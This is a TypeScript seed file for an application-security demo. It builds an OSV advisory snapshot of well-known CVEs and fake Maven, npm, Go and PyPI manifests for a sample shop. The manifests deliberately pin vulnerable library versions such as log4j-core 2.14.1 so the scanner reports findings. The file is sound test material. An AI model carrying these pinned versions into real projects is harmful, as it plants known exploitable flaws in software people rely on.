// App security demo data (`pnpm demo`, `pnpm dev:appsec`): the shop's dependency manifests matched
// against a curated OSV snapshot, IaC and secret scans, two API specs, five hours of HTTP traffic with
// nine attack campaigns in it, the security on-call's triage, and a small live feed of new attacks.
import { and, asc, eq, like, sql } from 'drizzle-orm';
import { rows } from '../src/api/helpers';
import { alertLogs, alerts, appsecDenylist, appsecEndpoints, appsecFindings, appsecSignals, notifications } from '../src/db/schema';
import { ackAlert } from '../src/engine/alerts';
import { setSetting } from '../src/engine/context';
import { addDenylistEntry, removeDenylistEntry } from '../src/security/appsec/denylist';
import { updateFindings } from '../src/security/appsec/findings';
import { putSpec } from '../src/security/appsec/inventory';
import { importOsvDump } from '../src/security/appsec/osv';
import { ingestManifest } from '../src/security/appsec/sca';
import { runScan } from '../src/security/appsec/scans';
import { runAppsecScan, scanTraces } from '../src/security/appsec/scanner';
import { appsecSettings, DIGEST_STATE_KEY, saveAppsecSettings, setScanState } from '../src/security/appsec/settings';
import { updateSignal } from '../src/security/appsec/signals';
import { writeLogs } from '../src/telemetry/logs/store';
import { writeSpans } from '../src/telemetry/traces/store';
import type { LogInput, SpanInput } from '../src/telemetry/types';
import type { DemoSeed } from './demo-kit';
import { resourceOf } from './demo-otel';
import { createShop, DAY, ENV, MINUTE, Random, seeded, type Service } from './demo-shop';

type Json = Record<string, unknown>;

const SECOND = 1000;
const iso = (ms: number) => new Date(ms).toISOString();
const errorText = (err: unknown) => (err instanceof Error ? err.message : String(err));
const fnv = (s: string) => {
  let h = 2166136261;
  for (let i = 0; i < s.length; i++) h = Math.imul(h ^ s.charCodeAt(i), 16777619) >>> 0;
  return h;
};

// ------------------------------------------------------------------ OSV snapshot

type Eco = 'Maven' | 'npm' | 'Go' | 'PyPI';
type OsvSeverity = 'CRITICAL' | 'HIGH' | 'MODERATE' | 'LOW';
/** GHSA suffix, CVE, ecosystem, package, [introduced, fixed) ranges, CVSS 3.1 metrics, severity, published, summary, details. */
type Advisory = [string, string, Eco, string, Array<[string, string]>, string, OsvSeverity, string, string, string];

const ADVISORIES: Advisory[] = [
  ['jfh8-c2jp-5v3q', 'CVE-2021-44228', 'Maven', 'org.apache.logging.log4j:log4j-core', [['2.13.0', '2.15.0'], ['2.4', '2.12.2'], ['2.0', '2.3.1']], 'AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H', 'CRITICAL', '2021-12-10',
    'Remote code execution through JNDI lookups in logged data (Log4Shell)',
    'Log4j 2 resolves ${jndi:...} lookups that appear in log messages and their parameters. Anyone who can get a string logged (a header, a form field) can make the JVM load and run a class from an LDAP or RMI server they control. Upgrade to 2.17.1 or later.'],
  ['7rjr-3q55-vv33', 'CVE-2021-45046', 'Maven', 'org.apache.logging.log4j:log4j-core', [['2.13.0', '2.16.0'], ['2.0', '2.12.2']], 'AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:H/A:H', 'CRITICAL', '2021-12-14',
    'Incomplete fix for Log4Shell in non-default layouts',
    'The 2.15.0 fix still evaluated lookups that reach a layout through Thread Context Map patterns, so some configurations remain open to data exfiltration and code execution. Fixed in 2.16.0 (2.12.2 for Java 7).'],
  ['36p3-wjmg-h94x', 'CVE-2022-22965', 'Maven', 'org.springframework:spring-beans', [['0', '5.2.20'], ['5.3.0', '5.3.18']], 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H', 'CRITICAL', '2022-03-31',
    'Remote code execution through data binding on JDK 9+ (Spring4Shell)',
    'Spring MVC and WebFlux expose the class loader to request parameter binding on JDK 9 and later. A crafted request can rewrite the Tomcat access log configuration and drop a web shell. Fixed in 5.3.18 and 5.2.20.'],
  ['599f-7c49-w659', 'CVE-2022-42889', 'Maven', 'org.apache.commons:commons-text', [['1.5', '1.10.0']], 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H', 'CRITICAL', '2022-10-13',
    'Code execution through string interpolation (Text4Shell)',
    'StringSubstitutor enables the script, dns and url lookups by default, so interpolating untrusted text can run code or reach arbitrary hosts. Version 1.10.0 turns them off.'],
  ['jjjh-jjxp-wpff', 'CVE-2022-42003', 'Maven', 'com.fasterxml.jackson.core:jackson-databind', [['2.4.0', '2.12.7.1'], ['2.13.0', '2.13.4.2']], 'AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H', 'HIGH', '2022-10-02',
    'Stack exhaustion through deeply nested arrays',
    'With UNWRAP_SINGLE_VALUE_ARRAYS enabled, deserializing deeply nested arrays recurses without a limit and can exhaust the stack. Fixed in 2.13.4.2 and 2.12.7.1.'],
  ['mjmj-j48q-9wg2', 'CVE-2022-1471', 'Maven', 'org.yaml:snakeyaml', [['0', '2.0']], 'AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H', 'HIGH', '2022-12-01',
    'Code execution when loading untrusted YAML with the default constructor',
    'The default Constructor instantiates any class a YAML tag names, which leads to code execution with gadget classes on the classpath. Use SafeConstructor or upgrade to 2.0, which restricts global tags.'],
  ['r38f-c4h4-hqq2', 'CVE-2022-31197', 'Maven', 'org.postgresql:postgresql', [['0', '42.2.26'], ['42.3.0', '42.3.7'], ['42.4.0', '42.4.1']], 'AV:N/AC:H/PR:L/UI:R/S:U/C:H/I:H/A:H', 'HIGH', '2022-08-03',
    'SQL injection through column names in ResultSet.refreshRow()',
    'refreshRow() builds its query from column names without escaping them, so a malicious column name can inject SQL. Fixed in 42.4.1, 42.3.7 and 42.2.26.'],
  ['35jh-r3h4-6jhm', 'CVE-2021-23337', 'npm', 'lodash', [['0', '4.17.21']], 'AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H', 'HIGH', '2021-02-15',
    'Command injection through the template function',
    'The variable option of _.template is inserted into generated code without validation, so attacker-controlled options run arbitrary code. Fixed in 4.17.21.'],
  ['rv95-896h-c2vc', 'CVE-2024-29041', 'npm', 'express', [['0', '4.19.2']], 'AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N', 'MODERATE', '2024-03-25',
    'Open redirect through malformed URLs',
    'res.location() and res.redirect() encode URLs in a way that lets some malformed URLs bypass allow lists and redirect users elsewhere. Fixed in 4.19.2.'],
  ['9wv6-86v2-598j', 'CVE-2024-45296', 'npm', 'path-to-regexp', [['0', '0.1.10'], ['0.2.0', '1.9.0'], ['2.0.0', '3.3.0'], ['4.0.0', '6.3.0'], ['7.0.0', '8.0.0']], 'AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H', 'HIGH', '2024-09-09',
    'Backtracking regular expressions with two parameters in one segment',
    'Routes with two parameters in one path segment compile to regular expressions that backtrack catastrophically, so a crafted URL ties up the event loop. Fixed in 0.1.10, 1.9.0, 3.3.0, 6.3.0 and 8.0.0.'],
  ['wf5p-g6vw-rhxx', 'CVE-2023-45857', 'npm', 'axios', [['0.8.1', '1.6.0']], 'AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N', 'MODERATE', '2023-11-08',
    'XSRF-TOKEN sent to third-party hosts',
    'axios adds the XSRF-TOKEN cookie value as a header to every request, including requests to other origins, which leaks the token. Fixed in 1.6.0.'],
  ['8hc4-vh64-cxmj', 'CVE-2024-39338', 'npm', 'axios', [['1.3.2', '1.7.4']], 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N', 'HIGH', '2024-08-09',
    'Server-side request forgery through protocol-relative URLs',
    'Server-side axios treats protocol-relative URLs as relative paths and sends the request to an unexpected host. Fixed in 1.7.4.'],
  ['c2qf-rxjj-qqgw', 'CVE-2022-25883', 'npm', 'semver', [['0', '5.7.2'], ['6.0.0', '6.3.1'], ['7.0.0', '7.5.2']], 'AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L', 'MODERATE', '2023-06-21',
    'Regular expression denial of service in range parsing',
    'new Range() on untrusted input can backtrack for a long time. Fixed in 7.5.2, 6.3.1 and 5.7.2.'],
  ['3h5v-q93c-6h6q', 'CVE-2024-37890', 'npm', 'ws', [['8.0.0', '8.17.1'], ['7.0.0', '7.5.10'], ['6.0.0', '6.2.3'], ['2.1.0', '5.2.4']], 'AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H', 'HIGH', '2024-06-17',
    'Server crash on a request with many headers',
    'An upgrade request with more headers than server.maxHeadersCount crashes a ws server. Fixed in 8.17.1, 7.5.10, 6.2.3 and 5.2.4.'],
  ['grv7-fg5c-xmjg', 'CVE-2024-4068', 'npm', 'braces', [['0', '3.0.3']], 'AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H', 'HIGH', '2024-05-14',
    'Memory exhaustion from unbalanced braces',
    'Input with many unbalanced braces makes the parser loop until the process runs out of memory. Fixed in 3.0.3.'],
  ['f82v-jwr5-mffw', 'CVE-2025-29927', 'npm', 'next', [['11.1.4', '12.3.5'], ['13.0.0', '13.5.9'], ['14.0.0', '14.2.25'], ['15.0.0', '15.2.3']], 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N', 'CRITICAL', '2025-03-21',
    'Authorization bypass in middleware',
    'A request carrying the internal x-middleware-subrequest header skips middleware entirely, including authentication and authorization checks implemented there. Fixed in 15.2.3, 14.2.25, 13.5.9 and 12.3.5.'],
  ['4v7x-pqxf-cx7m', 'CVE-2023-45288', 'Go', 'golang.org/x/net', [['0', '0.23.0']], 'AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L', 'MODERATE', '2024-04-03',
    'HTTP/2 CONTINUATION flood',
    'An HTTP/2 server keeps parsing header frames past the size limit, so a client streaming CONTINUATION frames burns CPU. Fixed in 0.23.0.'],
  ['m425-mq94-257g', 'CVE-2023-44487', 'Go', 'google.golang.org/grpc', [['0', '1.56.3'], ['1.57.0', '1.57.1'], ['1.58.0', '1.58.3']], 'AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H', 'HIGH', '2023-10-10',
    'HTTP/2 rapid reset denial of service',
    'Clients that open and immediately cancel streams make the server do unbounded work. Fixed in 1.56.3, 1.57.1 and 1.58.3 by limiting concurrent stream handlers.'],
  ['45x7-px36-x8w8', 'CVE-2023-48795', 'Go', 'golang.org/x/crypto', [['0', '0.17.0']], 'AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:H/A:N', 'MODERATE', '2023-12-18',
    'SSH prefix truncation (Terrapin)',
    'A machine in the middle can drop messages at the start of the encrypted SSH channel and downgrade extension negotiation. Fixed in 0.17.0 with strict key exchange.'],
  ['v778-237x-gjrc', 'CVE-2024-45337', 'Go', 'golang.org/x/crypto', [['0', '0.31.0']], 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N', 'CRITICAL', '2024-12-11',
    'Authorization bypass through misuse of PublicKeyCallback',
    'Servers that authorize on the last key passed to ServerConfig.PublicKeyCallback can be fooled by a client that offers several keys. Fixed in 0.31.0.'],
  ['9wx4-h78v-vm56', 'CVE-2024-35195', 'PyPI', 'requests', [['0', '2.32.0']], 'AV:L/AC:H/PR:H/UI:R/S:U/C:H/I:H/A:N', 'MODERATE', '2024-05-20',
    'Certificate verification stays off for a whole Session',
    'After a first request with verify=False, later requests to the same host on that Session skip certificate verification even when they ask for it. Fixed in 2.32.0.'],
  ['34jh-p97f-mpxf', 'CVE-2024-37891', 'PyPI', 'urllib3', [['0', '1.26.19'], ['2.0.0', '2.2.2']], 'AV:N/AC:H/PR:H/UI:N/S:U/C:H/I:N/A:N', 'MODERATE', '2024-06-17',
    'Proxy-Authorization header kept on cross-origin redirects',
    'When the header is set manually, urllib3 forwards it to the redirect target. Fixed in 2.2.2 and 1.26.19.'],
  ['h75v-3vvj-5mfj', 'CVE-2024-34064', 'PyPI', 'jinja2', [['0', '3.1.4']], 'AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:L/A:N', 'MODERATE', '2024-05-06',
    'Attribute injection through the xmlattr filter',
    'xmlattr accepts keys containing spaces, /, > or =, so user-controlled keys can inject extra HTML attributes. Fixed in 3.1.4.'],
  ['3f63-hfp8-52jq', 'CVE-2023-50447', 'PyPI', 'pillow', [['0', '10.2.0']], 'AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H', 'HIGH', '2024-01-19',
    'Arbitrary code execution through ImageMath.eval',
    'The environment argument of PIL.ImageMath.eval lets callers that pass user input reach Python builtins. Fixed in 10.2.0.'],
  ['8q59-q68h-6hv4', 'CVE-2020-14343', 'PyPI', 'pyyaml', [['0', '5.4']], 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H', 'CRITICAL', '2021-02-09',
    'Arbitrary code execution through full_load',
    'yaml.full_load and FullLoader still construct arbitrary Python objects from tags such as !!python/object/new. Fixed in 5.4.'],
];

const osvRecord = ([id, cve, eco, name, ranges, metrics, severity, published, summary, details]: Advisory) => ({
  schema_version: '1.6.0',
  id: `GHSA-${id}`,
  aliases: [cve],
  summary,
  details,
  published: `${published}T00:00:00Z`,
  modified: `${published}T00:00:00Z`,
  severity: [{ type: 'CVSS_V3', score: `CVSS:3.1/${metrics}` }],
  affected: [
    {
      package: { ecosystem: eco, name },
      ranges: ranges.map(([introduced, fixed]) => ({ type: eco === 'npm' || eco === 'Go' ? 'SEMVER' : 'ECOSYSTEM', events: [{ introduced }, { fixed }] })),
    },
  ],
  references: [
    { type: 'ADVISORY', url: `https://nvd.nist.gov/vuln/detail/${cve}` },
    { type: 'WEB', url: `https://github.com/advisories/GHSA-${id}` },
  ],
  database_specific: { severity },
});

// ------------------------------------------------------------------ manifests

interface Pkg {
  name: string;
  version: string;
  license?: string;
  deps?: string[];
  dev?: boolean;
}

function cyclonedx(eco: 'maven' | 'pypi', app: { group?: string; name: string; version: string }, pkgs: Pkg[], direct: string[], tool: { name: string; version: string }, at: number, serial: string): string {
  const purl = (name: string, version: string) => (eco === 'maven' ? `pkg:maven/${name.replace(':', '/')}@${version}` : `pkg:pypi/${name}@${version}`);
  const ref = new Map(pkgs.map((p) => [p.name, purl(p.name, p.version)]));
  const root = purl(app.group ? `${app.group}:${app.name}` : app.name, app.version);
  const refs = (names: string[]) => names.map((n) => ref.get(n)).filter((r): r is string => Boolean(r));
  const split = (name: string) => {
    const i = name.indexOf(':');
    return i > 0 ? { group: name.slice(0, i), name: name.slice(i + 1) } : { name };
  };
  return JSON.stringify(
    {
      bomFormat: 'CycloneDX',
      specVersion: '1.5',
      serialNumber: `urn:uuid:${serial}`,
      version: 1,
      metadata: {
        timestamp: iso(at),
        tools: { components: [{ type: 'application', name: tool.name, version: tool.version }] },
        component: { type: 'application', 'bom-ref': root, ...(app.group ? { group: app.group } : {}), name: app.name, version: app.version, purl: root },
      },
      components: pkgs.map((p) => ({
        type: 'library',
        'bom-ref': ref.get(p.name),
        ...split(p.name),
        version: p.version,
        scope: p.dev ? 'excluded' : 'required',
        ...(p.license ? { licenses: [{ license: { id: p.license } }] } : {}),
        purl: ref.get(p.name),
      })),
      dependencies: [{ ref: root, dependsOn: refs(direct) }, ...pkgs.map((p) => ({ ref: ref.get(p.name)!, dependsOn: refs(p.deps ?? []) }))],
    },
    null,
    2,
  );
}

function packageLock(app: { name: string; version: string }, pkgs: Pkg[], direct: string[], devDirect: string[], integrity: () => string): string {
  const by = new Map(pkgs.map((p) => [p.name, p]));
  const ranges = (names: string[]) => Object.fromEntries(names.map((n) => [n, `^${by.get(n)?.version ?? '0.0.0'}`]));
  const packages: Json = { '': { name: app.name, version: app.version, license: 'UNLICENSED', dependencies: ranges(direct), devDependencies: ranges(devDirect) } };
  for (const p of [...pkgs].sort((a, b) => a.name.localeCompare(b.name))) {
    packages[`node_modules/${p.name}`] = {
      version: p.version,
      resolved: `https://registry.npmjs.org/${p.name}/-/${p.name.split('/').pop()}-${p.version}.tgz`,
      integrity: integrity(),
      ...(p.dev ? { dev: true } : {}),
      ...(p.license ? { license: p.license } : {}),
      ...(p.deps?.length ? { dependencies: ranges(p.deps) } : {}),
    };
  }
  return JSON.stringify({ name: app.name, version: app.version, lockfileVersion: 3, requires: true, packages }, null, 2);
}

const goMod = (module: string, direct: Array<[string, string]>, indirect: Array<[string, string]>) =>
  [`module ${module}`, '', 'go 1.22', '', 'require (', ...direct.map(([m, v]) => `\t${m} ${v}`), ')', '', 'require (', ...indirect.map(([m, v]) => `\t${m} ${v} // indirect`), ')', ''].join('\n');

const M = {
  starterWeb: 'org.springframework.boot:spring-boot-starter-web',
  starter: 'org.springframework.boot:spring-boot-starter',
  starterJson: 'org.springframework.boot:spring-boot-starter-json',
  starterTomcat: 'org.springframework.boot:spring-boot-starter-tomcat',
  boot: 'org.springframework.boot:spring-boot',
  autoconfigure: 'org.springframework.boot:spring-boot-autoconfigure',
  tomcat: 'org.apache.tomcat.embed:tomcat-embed-core',
  web: 'org.springframework:spring-web',
  webmvc: 'org.springframework:spring-webmvc',
  context: 'org.springframework:spring-context',
  beans: 'org.springframework:spring-beans',
  core: 'org.springframework:spring-core',
  databind: 'com.fasterxml.jackson.core:jackson-databind',
  jacksonCore: 'com.fasterxml.jackson.core:jackson-core',
  annotations: 'com.fasterxml.jackson.core:jackson-annotations',
  snakeyaml: 'org.yaml:snakeyaml',
  log4j: 'org.apache.logging.log4j:log4j-core',
  log4jApi: 'org.apache.logging.log4j:log4j-api',
  text: 'org.apache.commons:commons-text',
  lang3: 'org.apache.commons:commons-lang3',
  postgresql: 'org.postgresql:postgresql',
  lettuce: 'io.lettuce:lettuce-core',
  grpc: 'io.grpc:grpc-netty-shaded',
  micrometer: 'io.micrometer:micrometer-registry-prometheus',
  otel: 'io.opentelemetry:opentelemetry-api',
};

function checkoutPackages(v: { jackson: string; commonsText: string; postgresql: string }): Pkg[] {
  const boot = '2.6.3';
  const spring = '5.3.15';
  const apache = (name: string, version: string, deps?: string[]): Pkg => ({ name, version, license: 'Apache-2.0', ...(deps ? { deps } : {}) });
  return [
    apache(M.starterWeb, boot, [M.starter, M.starterJson, M.starterTomcat, M.web, M.webmvc]),
    apache(M.starter, boot, [M.boot, M.autoconfigure, M.snakeyaml, M.core]),
    apache(M.starterJson, boot, [M.databind]),
    apache(M.starterTomcat, boot, [M.tomcat]),
    apache(M.boot, boot, [M.core, M.context]),
    apache(M.autoconfigure, boot, [M.boot]),
    apache(M.tomcat, '9.0.56'),
    apache(M.web, spring, [M.beans, M.core]),
    apache(M.webmvc, spring, [M.context, M.web, M.beans]),
    apache(M.context, spring, [M.beans, M.core]),
    apache(M.beans, spring, [M.core]),
    apache(M.core, spring),
    apache(M.databind, v.jackson, [M.jacksonCore, M.annotations]),
    apache(M.jacksonCore, v.jackson),
    apache(M.annotations, v.jackson),
    apache(M.snakeyaml, '1.30'),
    apache(M.log4j, '2.14.1', [M.log4jApi]),
    apache(M.log4jApi, '2.14.1'),
    apache(M.text, v.commonsText, [M.lang3]),
    apache(M.lang3, '3.12.0'),
    { name: M.postgresql, version: v.postgresql, license: 'BSD-2-Clause' },
    apache(M.lettuce, '6.1.6.RELEASE'),
    apache(M.grpc, '1.44.0'),
    apache(M.micrometer, '1.8.2'),
    apache(M.otel, '1.22.0'),
  ];
}
const CHECKOUT_DIRECT = [M.starterWeb, M.log4j, M.text, M.postgresql, M.lettuce, M.grpc, M.micrometer, M.otel];

function frontendPackages(v: { axios: string; express: string; semver: string }): Pkg[] {
  const mit = (name: string, version: string, deps?: string[], dev?: boolean): Pkg => ({ name, version, license: 'MIT', ...(deps ? { deps } : {}), ...(dev ? { dev } : {}) });
  const newExpress = v.express !== '4.18.2';
  return [
    mit('next', '14.1.0', ['@next/env', '@swc/helpers', 'busboy', 'caniuse-lite', 'graceful-fs', 'postcss', 'styled-jsx']),
    mit('@next/env', '14.1.0'),
    { name: '@swc/helpers', version: '0.5.2', license: 'Apache-2.0', deps: ['tslib'] },
    { name: 'tslib', version: '2.6.2', license: '0BSD' },
    mit('busboy', '1.6.0', ['streamsearch']),
    mit('streamsearch', '1.1.0'),
    { name: 'caniuse-lite', version: '1.0.30001587', license: 'CC-BY-4.0' },
    { name: 'graceful-fs', version: '4.2.11', license: 'ISC' },
    mit('postcss', '8.4.31', ['nanoid', 'picocolors', 'source-map-js']),
    mit('nanoid', '3.3.7'),
    { name: 'picocolors', version: '1.0.0', license: 'ISC' },
    { name: 'source-map-js', version: '1.0.2', license: 'BSD-3-Clause' },
    mit('styled-jsx', '5.1.1', ['client-only']),
    mit('client-only', '0.0.1'),
    mit('react', '18.2.0', ['loose-envify']),
    mit('react-dom', '18.2.0', ['loose-envify', 'scheduler']),
    mit('loose-envify', '1.4.0', ['js-tokens']),
    mit('js-tokens', '4.0.0'),
    mit('scheduler', '0.23.0', ['loose-envify']),
    mit('express', v.express, ['body-parser', 'cookie', 'path-to-regexp', 'qs', 'send']),
    mit('body-parser', newExpress ? '1.20.2' : '1.20.1', ['qs']),
    mit('cookie', newExpress ? '0.6.0' : '0.5.0'),
    mit('path-to-regexp', '0.1.7'),
    { name: 'qs', version: '6.11.0', license: 'BSD-3-Clause' },
    mit('send', '0.18.0', ['ms']),
    mit('ms', '2.1.3'),
    mit('lodash', '4.17.20'),
    mit('axios', v.axios, ['follow-redirects', 'form-data', 'proxy-from-env']),
    mit('follow-redirects', '1.15.6'),
    mit('form-data', '4.0.0', ['asynckit', 'combined-stream', 'mime-types']),
    mit('asynckit', '0.4.0'),
    mit('combined-stream', '1.0.8', ['delayed-stream']),
    mit('delayed-stream', '1.0.0'),
    mit('mime-types', '2.1.35', ['mime-db']),
    mit('mime-db', '1.52.0'),
    mit('proxy-from-env', '1.1.0'),
    { name: 'ckeditor5', version: '41.1.0', license: 'GPL-2.0-or-later' },
    mit('ws', '8.13.0'),
    mit('http-proxy-middleware', '2.0.6', ['http-proxy', 'is-glob', 'is-plain-obj', 'micromatch']),
    mit('http-proxy', '1.18.1', ['eventemitter3', 'follow-redirects', 'requires-port']),
    mit('eventemitter3', '4.0.7'),
    mit('requires-port', '1.0.0'),
    mit('is-glob', '4.0.3', ['is-extglob']),
    mit('is-extglob', '2.1.1'),
    mit('is-plain-obj', '3.0.0'),
    mit('micromatch', '4.0.5', ['braces', 'picomatch']),
    mit('braces', '3.0.2', ['fill-range']),
    mit('fill-range', '7.0.1', ['to-regex-range']),
    mit('to-regex-range', '5.0.1', ['is-number']),
    mit('is-number', '7.0.0'),
    mit('picomatch', '2.3.1'),
    mit('jsonwebtoken', '9.0.1', ['jws', 'ms', 'semver']),
    mit('jws', '3.2.2'),
    { name: 'semver', version: v.semver, license: 'ISC', deps: ['lru-cache'] },
    { name: 'lru-cache', version: '6.0.0', license: 'ISC', deps: ['yallist'] },
    { name: 'yallist', version: '4.0.0', license: 'ISC' },
    mit('zod', '3.22.4'),
    { name: '@opentelemetry/api', version: '1.7.0', license: 'Apache-2.0' },
    { name: '@opentelemetry/sdk-node', version: '0.48.0', license: 'Apache-2.0', deps: ['@opentelemetry/api'] },
    { name: 'typescript', version: '5.3.3', license: 'Apache-2.0', dev: true },
    mit('eslint', '8.56.0', undefined, true),
    mit('@types/node', '20.11.5', ['undici-types'], true),
    mit('undici-types', '5.26.5', undefined, true),
    mit('@types/react', '18.2.48', undefined, true),
  ];
}
const FRONTEND_DIRECT = ['next', 'react', 'react-dom', 'express', 'lodash', 'axios', 'ckeditor5', 'ws', 'http-proxy-middleware', 'jsonwebtoken', 'zod', '@opentelemetry/api', '@opentelemetry/sdk-node'];
const FRONTEND_DEV = ['typescript', 'eslint', '@types/node', '@types/react'];

const SEARCH_PACKAGES: Pkg[] = [
  { name: 'fastapi', version: '0.109.2', license: 'MIT', deps: ['starlette', 'pydantic', 'typing-extensions'] },
  { name: 'starlette', version: '0.36.3', license: 'BSD-3-Clause', deps: ['anyio'] },
  { name: 'anyio', version: '4.2.0', license: 'MIT', deps: ['idna', 'sniffio'] },
  { name: 'sniffio', version: '1.3.0', license: 'MIT' },
  { name: 'pydantic', version: '2.6.1', license: 'MIT', deps: ['pydantic-core', 'annotated-types', 'typing-extensions'] },
  { name: 'pydantic-core', version: '2.16.2', license: 'MIT', deps: ['typing-extensions'] },
  { name: 'annotated-types', version: '0.6.0', license: 'MIT' },
  { name: 'typing-extensions', version: '4.9.0', license: 'PSF-2.0' },
  { name: 'uvicorn', version: '0.27.1', license: 'BSD-3-Clause', deps: ['click', 'h11'] },
  { name: 'click', version: '8.1.7', license: 'BSD-3-Clause' },
  { name: 'h11', version: '0.14.0', license: 'MIT' },
  { name: 'elasticsearch', version: '8.12.0', license: 'Apache-2.0', deps: ['elastic-transport'] },
  { name: 'elastic-transport', version: '8.12.0', license: 'Apache-2.0', deps: ['urllib3', 'certifi'] },
  { name: 'redis', version: '5.0.1', license: 'MIT' },
  { name: 'httpx', version: '0.26.0', license: 'BSD-3-Clause', deps: ['anyio', 'certifi', 'httpcore', 'idna', 'sniffio'] },
  { name: 'httpcore', version: '1.0.2', license: 'BSD-3-Clause', deps: ['certifi', 'h11'] },
  { name: 'requests', version: '2.31.0', license: 'Apache-2.0', deps: ['charset-normalizer', 'idna', 'urllib3', 'certifi'] },
  { name: 'urllib3', version: '2.0.7', license: 'MIT' },
  { name: 'idna', version: '3.6', license: 'BSD-3-Clause' },
  { name: 'certifi', version: '2023.11.17', license: 'MPL-2.0' },
  { name: 'charset-normalizer', version: '3.3.2', license: 'MIT' },
  { name: 'jinja2', version: '3.1.3', license: 'BSD-3-Clause', deps: ['markupsafe'] },
  { name: 'markupsafe', version: '2.1.5', license: 'BSD-3-Clause' },
  { name: 'pillow', version: '10.1.0', license: 'HPND' },
  { name: 'pymupdf', version: '1.23.8', license: 'AGPL-3.0-only' },
  { name: 'opentelemetry-api', version: '1.22.0', license: 'Apache-2.0' },
  { name: 'pyyaml', version: '5.3.1', license: 'MIT', dev: true },
  { name: 'pytest', version: '8.0.0', license: 'MIT', dev: true, deps: ['pluggy', 'iniconfig'] },
  { name: 'pluggy', version: '1.4.0', license: 'MIT', dev: true },
  { name: 'iniconfig', version: '2.0.0', license: 'MIT', dev: true },
];
const SEARCH_DIRECT = ['fastapi', 'uvicorn', 'elasticsearch', 'redis', 'httpx', 'requests', 'jinja2', 'pillow', 'pymupdf', 'opentelemetry-api', 'pyyaml', 'pytest'];

const paymentsMod = (v: { grpc: string; net: string; crypto: string }) =>
  goMod(
    'github.com/acme/shop/payments',
    [
      ['github.com/jackc/pgx/v5', 'v5.5.5'],
      ['github.com/redis/go-redis/v9', 'v9.5.1'],
      ['github.com/stripe/stripe-go/v76', 'v76.25.0'],
      ['go.opentelemetry.io/contrib/instrumentation/google.golang.org/grpc/otelgrpc', 'v0.46.1'],
      ['go.opentelemetry.io/otel', 'v1.21.0'],
      ['go.opentelemetry.io/otel/sdk', 'v1.21.0'],
      ['google.golang.org/grpc', v.grpc],
      ['google.golang.org/protobuf', 'v1.33.0'],
    ],
    [
      ['github.com/cespare/xxhash/v2', 'v2.2.0'],
      ['github.com/dgryski/go-rendezvous', 'v0.0.0-20200823014737-9f7001d12a5f'],
      ['github.com/go-logr/logr', 'v1.3.0'],
      ['github.com/jackc/pgpassfile', 'v1.0.0'],
      ['github.com/jackc/pgservicefile', 'v0.0.0-20221227161230-091c0ba34f0a'],
      ['github.com/jackc/puddle/v2', 'v2.2.1'],
      ['golang.org/x/crypto', v.crypto],
      ['golang.org/x/net', v.net],
      ['golang.org/x/sync', 'v0.6.0'],
      ['golang.org/x/sys', 'v0.18.0'],
      ['golang.org/x/text', 'v0.14.0'],
      ['google.golang.org/genproto/googleapis/rpc', 'v0.0.0-20240318140521-94a12d6c2237'],
    ],
  );

const GATEWAY_MOD = goMod(
  'github.com/acme/shop/api-gateway',
  [
    ['github.com/go-chi/chi/v5', 'v5.0.12'],
    ['github.com/golang-jwt/jwt/v5', 'v5.2.1'],
    ['github.com/redis/go-redis/v9', 'v9.5.1'],
    ['go.opentelemetry.io/contrib/instrumentation/google.golang.org/grpc/otelgrpc', 'v0.49.0'],
    ['go.opentelemetry.io/contrib/instrumentation/net/http/otelhttp', 'v0.49.0'],
    ['go.opentelemetry.io/otel', 'v1.24.0'],
    ['google.golang.org/grpc', 'v1.58.2'],
  ],
  [
    ['github.com/cespare/xxhash/v2', 'v2.2.0'],
    ['github.com/felixge/httpsnoop', 'v1.0.4'],
    ['github.com/go-logr/logr', 'v1.4.1'],
    ['golang.org/x/crypto', 'v0.31.0'],
    ['golang.org/x/net', 'v0.22.0'],
    ['golang.org/x/sys', 'v0.28.0'],
    ['golang.org/x/text', 'v0.21.0'],
    ['google.golang.org/protobuf', 'v1.33.0'],
  ],
);

const WORKER_LOCK = [
  '# This is a Gradle generated file for dependency locking.',
  '# Manual edits can break the build and are not advised.',
  '# This file is expected to be part of source control.',
  ...[
    'com.fasterxml.jackson.core:jackson-annotations:2.13.3',
    'com.fasterxml.jackson.core:jackson-core:2.13.3',
    'com.fasterxml.jackson.core:jackson-databind:2.13.3',
    'io.lettuce:lettuce-core:6.1.6.RELEASE',
    'org.apache.commons:commons-lang3:3.12.0',
    'org.apache.commons:commons-text:1.10.0',
    'org.apache.kafka:kafka-clients:3.4.1',
    'org.apache.logging.log4j:log4j-api:2.17.1',
    'org.apache.logging.log4j:log4j-core:2.17.1',
    'org.postgresql:postgresql:42.5.4',
    'org.springframework:spring-beans:5.3.31',
    'org.springframework:spring-context:5.3.31',
    'org.springframework:spring-core:5.3.31',
    'org.yaml:snakeyaml:1.33',
  ].map((c) => `${c}=compileClasspath,runtimeClasspath`),
  'org.junit.jupiter:junit-jupiter-api:5.10.1=testCompileClasspath,testRuntimeClasspath',
  'org.junit.jupiter:junit-jupiter-engine:5.10.1=testRuntimeClasspath',
  'empty=annotationProcessor',
  '',
].join('\n');

// ------------------------------------------------------------------ IaC, secrets and API specs

const CHECKOUT_IMAGE = '123456789012.dkr.ecr.us-east-1.amazonaws.com/shop/checkout';
